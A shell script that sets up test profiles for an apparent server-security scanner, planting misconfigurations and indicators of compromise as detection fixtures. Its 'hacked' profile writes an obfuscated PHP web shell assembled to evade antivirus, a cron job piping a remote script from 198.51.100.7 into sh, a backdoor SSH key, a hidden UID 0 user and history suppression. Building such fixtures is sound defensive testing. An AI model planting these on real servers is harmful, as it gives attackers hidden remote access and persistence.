#!/bin/sh
# Apply a test profile on top of the base image (spec section 15).
#   clean     — nothing to report (baseline for "zero findings")
#   dirty     — planted problems; the list the tests expect is PLANTED in tests/test_server_rules.py
#   equipped  — detection tooling present (filled in stage 7)
# $1 = profile, $2 = php.ini used by FPM, $3 = FPM pool file
set -e
PROFILE="$1"
PHPINI="$2"
POOL="$3"
SITECONF=$(ls /etc/nginx/sites-enabled/site.conf /etc/nginx/conf.d/site.conf 2>/dev/null | head -n 1)

db_init() {
  # executed by the entrypoint once mariadb is up
  cat > /opt/guard-test/db-init.sql <<EOF
CREATE DATABASE IF NOT EXISTS site;
CREATE USER IF NOT EXISTS 'site'@'localhost' IDENTIFIED BY 'Guard-Test-Db-Pass-2026';
CREATE USER IF NOT EXISTS 'site'@'127.0.0.1' IDENTIFIED BY 'Guard-Test-Db-Pass-2026';
$1
FLUSH PRIVILEGES;
EOF
}

case "$PROFILE" in
  clean)
    chmod 640 /var/www/site/.env
    # WEB-03 guard: PHP is not executed in uploads
    sed -i 's#^    index index.php;#    index index.php;\n    location ~* ^/uploads/.*\\.php$ { deny all; }#' "$SITECONF"
    # FS-06/FS-07 guard: a backup that leaves the server
    printf '30 3 * * * root mysqldump --all-databases | gzip > /var/backups/db.sql.gz && rclone copy /var/backups remote:site-backup\n' > /etc/cron.d/guard-backup
    db_init "GRANT SELECT, INSERT, UPDATE, DELETE ON site.* TO 'site'@'localhost'; GRANT SELECT, INSERT, UPDATE, DELETE ON site.* TO 'site'@'127.0.0.1';"
    ;;
  dirty)
    # SRV-01: root login with password
    printf 'PermitRootLogin yes\nPasswordAuthentication yes\n' > /etc/ssh/sshd_config.d/00-dirty.conf
    echo 'root:Guard-Test-Root-2026' | chpasswd
    # FS-01: secrets world-readable (other users with a shell exist: deployer, passuser)
    chmod 644 /var/www/site/.env
    # PHP-04: allow_url_include in the FPM php.ini (on Ubuntu the CLI php.ini differs)
    sed -i 's/^allow_url_include.*/allow_url_include = On/' "$PHPINI"
    # PHP-06: FPM pool runs as the owner of the code
    sed -i 's/^user = .*/user = siteuser/; s/^group = .*/group = siteuser/' "$POOL"
    # WEB-07: credentials in the access log format
    printf "log_format guardleak '\$remote_addr \$http_authorization \$request';\naccess_log /var/log/nginx/guard.log guardleak;\n" \
      > /etc/nginx/conf.d/00-guard-log.conf
    # FS-03: database dump inside the document root
    printf -- '-- MariaDB dump\nINSERT INTO users VALUES (1);\n' > /var/www/site/public/backup.sql
    chown siteuser:siteuser /var/www/site/public/backup.sql
    # DB-03: the application's DB account can do everything
    db_init "GRANT ALL PRIVILEGES ON *.* TO 'site'@'localhost' WITH GRANT OPTION; GRANT ALL PRIVILEGES ON *.* TO 'site'@'127.0.0.1' WITH GRANT OPTION;"
    # FS-06: no backups at all (nothing to add)
    ;;
  web)
    chmod 640 /var/www/site/.env
    db_init ""
    /opt/guard-test/web.sh
    ;;
  hacked)
    # IOC fixtures (plan 7.x); the expected list is PLANTED_IOC in tests/test_ioc_live.py.
    # Shell code is assembled from pieces: a literal web shell in this file is quarantined by Windows Defender.
    chmod 640 /var/www/site/.env
    db_init ""
    W=/var/www/site/public
    E=ev; E="${E}al"; B=base64; P=POST
    mkdir -p "$W/uploads/2026/11" "$W/lib"
    # IOC-01: web shell in uploads; trap: the "Silence is golden" stub
    printf '<?php @%s(%s_decode($_%s["c"])); ?>\n' "$E" "$B" "$P" > "$W/uploads/2026/11/thumb.php"
    printf '<?php // Silence is golden.\n' > "$W/uploads/index.php"
    # IOC-03 trap: encoded licensed module, no link to request input
    printf '<?php %s(%s_decode("ZWNobyAnbGljZW5zZWQnOw==")); ?>\n' "$E" "$B" > "$W/lib/encoded.php"
    # IOC-04: prepend to a file in /tmp
    printf 'auto_prepend_file=/tmp/.sess.php\n' > "$W/.user.ini"
    chown -R siteuser:siteuser /var/www/site
    # IOC-05: cron fetches and runs code; trap: certbot renew
    printf '*/10 * * * * root curl -fsSL http://198.51.100.7/u.sh | %s\n' sh > /etc/cron.d/sys-update
    printf '0 3 * * * root certbot -q renew\n' > /etc/cron.d/certbot
    # IOC-06: SSH key for the web server account
    mkdir -p /var/www/.ssh
    sed 's/ guard-test$/ backdoor@203.0.113.66/' /opt/guard-test/keys/guard_test_ed25519.pub > /var/www/.ssh/authorized_keys
    chown -R www-data:www-data /var/www/.ssh
    # IOC-09: second UID 0; non-empty ld.so.preload (libc is loaded anyway — only "not empty" matters)
    useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm
    ls /lib/*-linux-gnu/libc.so.6 | head -n 1 > /etc/ld.so.preload
    # IOC-12: root history to /dev/null
    ln -sf /dev/null /root/.bash_history
    ;;
  equipped)
    chmod 640 /var/www/site/.env
    db_init ""
    ;;
  *)
    echo "unknown profile $PROFILE" >&2
    exit 1
    ;;
esac
